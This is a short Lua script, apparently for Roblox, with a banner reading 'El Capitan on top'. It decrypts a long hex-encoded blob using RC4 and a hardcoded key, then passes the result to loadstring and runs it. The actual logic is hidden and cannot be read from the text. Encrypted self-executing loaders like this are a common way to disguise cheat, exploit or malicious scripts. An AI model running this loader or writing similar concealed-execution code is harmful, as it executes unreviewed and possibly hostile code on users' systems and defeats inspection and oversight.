--[[ ⚓ El Capitan on top ]]
local k="d96acfcf602570c591b03bf9cb5e5e0cd9bb3234a5687858008d9902c5da12a8"
local d="a3fd914f3b23a6f3456e70efb20ad38ae44b6d60cf52aa2e6a819606e8e875014d4f86e023b8d0505da98a26012c6e9fc619ccae74372dd9cfb2163b8e64dc635d71ea031f60c76e2cc57c2064623eaec4f31aebd63208912a7b7fa2610b9180002cdde6956d29679fe118e3d0fdd73c25d5689efa1072ece731184d0d41b828eb957ef5a58ae6ded4d80d3230fa043916718b1ac356118a847f9da0094a9a070b5955e60c041aa465acd3fdbe4a0d7eba9b4e106b229f6c1be30c7d9863558983f0619cdb866222c37820287cb283af5642d2d89538a27193fbde4cd07e4319437636e08ac0227bf17439a4a6f7116981dfc563bdede25f4c1da067e6ac656789d55fa73e4fe4965580eec0c0ed9fd15cce2700ba35544abafd57e9ef74f075cb0cf2e5a32782f5bfc2608af85a7ed2e78cae067a3536b4e4419eade43009881cba29058eb7c961cef9d94a1a52aef312cba709a381e492eb21bc85d19986242ae893b6b24dca9c78e091de78923e44595b14aa6b14a509d6480b4c4dc0765902a9521bcbd267164f88de702a0cd56baa0626121cff523e7d974c5f026bf9b4aa46bb920017635fae4a02ce1a3c1180d6eee4f2ceee2d17b108205669017f49efeba4d0bf8cd6e734c16f222b07ec83eb292191b38aed28e7fe02d6a14ea772b20d3b"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
